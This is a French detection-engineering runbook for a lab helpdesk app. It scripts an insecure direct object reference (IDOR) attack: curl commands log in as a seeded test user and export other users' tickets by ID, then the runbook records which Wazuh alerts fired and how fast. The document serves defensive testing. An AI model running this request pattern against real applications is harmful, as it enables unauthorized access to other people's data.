# Runbook -- RB-04 Accès non autorisé aux exports de tickets (IDOR)

Référence : `attacks/attack-plans/AP-04-idor.md`.

## Prérequis

- Pile applicative démarrée, règles 100400, 100403 chargées.
- Session authentifiée (`jdupont@supportdesk.local` / `User_123`, id 2 dans le seed).
- Le contrat v0.2.0 (champ `is_owner`) est déployé côté application.

## Rappel des données de seed

`jdupont` (id 2) est propriétaire des tickets 1, 2, 4, 6, 8 et 10. Les autres tickets (3, 5, 7, 9, 11, ...) appartiennent à d'autres utilisateurs (`mmartin`, `tchamberlain`, etc.) : ce sont les cibles de ce scénario.

## Commandes

```bash
BASE=http://localhost:3000
JAR=/tmp/cookies-rb04.txt
rm -f "$JAR"
curl -s -c "$JAR" -d "email=jdupont@supportdesk.local&password=User_123" "$BASE/login" -o /dev/null

# 1. Export d'un ticket appartenant à jdupont (référence, ne doit PAS déclencher 100400)
curl -s -b "$JAR" -o /dev/null "$BASE/tickets/1/export"

# 2. Export du ticket 3 (mmartin) -- premier export d'un ticket d'autrui : doit déclencher 100400
curl -s -b "$JAR" -o /dev/null "$BASE/tickets/3/export"

# 3. Exfiltration : exports en rafale de tickets d'autrui -- doit déclencher 100403 après le 5e
for id in 5 7 8 9 11; do
  curl -s -b "$JAR" -o /dev/null "$BASE/tickets/$id/export"
done
```

## Exécution automatisée

```bash
python attacks/run-scenarios.py RB-04
```

Mêmes requêtes que ci-dessus, avec une `X-Forwarded-For` dédiée ; le script attend les alertes dans l'indexer et calcule les délais.

## Observations attendues

| Étape | Attendu |
|---|---|
| 1 (ticket propre) | Aucune alerte 100400 (événement `ticket_export` avec `is_owner=true`) |
| 2 (ticket 3, 1er export d'autrui) | Alerte 100400 (niveau 7) |
| 3 (lot 5, 7, 8, 9, 11 : 4 exports d'autrui + le ticket 8 propre) | Alerte 100403 (niveau 10) au 5e export d'autrui au total |

## Résultat obtenu (05/11/2026)

Exécution du 05/11/2026 sur la pile complète (`docker compose up -d --wait`, Docker Desktop Windows 11), par `python attacks/run-scenarios.py` qui envoie exactement les requêtes du bloc ci-dessus avec une `X-Forwarded-For` propre au scénario. Résultats bruts : `attacks/results/scenarios-20261105T100855Z.json`. Horodatages UTC, horloge de la VM Docker (application et manager) ; délai de détection = horodatage de l'alerte (manager) − horodatage de la ligne de log. `source_ip` : `203.0.113.14`.

Correction du rappel de seed : `jdupont` (id 2) possède les tickets 1, 2, 4, 6, **8** et 10. Le lot 5, 7, 8, 9, 11 contient donc 4 tickets d'autrui (5, 7, 9, 11) et un ticket propre (8).

| Étape | Résultat |
|---|---|
| 1. Export du ticket 1 (propre) | Aucune alerte (`ticket_export`, `is_owner=true`) : **conforme** |
| 2. Export du ticket 3 (mmartin) | Alerte de contrôle d'accès, 0,47 s après le log |
| 3. Lot 5, 7, 8, 9, 11 | Ticket 8 sans alerte (propre) ; 5 exports d'autrui au total (3, 5, 7, 9, 11) → **1 × 100403** (niveau 10) et 4 × 100400 (niveau 7) |
| Dwell time du scénario | 0,51 s |
| Conformité au critère de succès de AP-04 | **Oui** |

Observation : les 7 exports arrivent en 0,12 s dans le même lot de lecture. `wazuh-analysisd` les traite en parallèle : lors de cette exécution, 100403 a été attribuée à l'export du ticket 3 (journalisé en premier) parce qu'il a été *traité* en dernier. Dans RB-06 (même règle, même jour), elle portait bien sur le 5e export journalisé. Le nombre d'alertes (5 exports d'autrui → 4 × 100400 + 1 × 100403) et le délai sont stables ; seul l'événement porteur de l'alerte à seuil varie.

## Nettoyage

Aucun état à nettoyer (export en lecture seule, aucune modification des tickets).
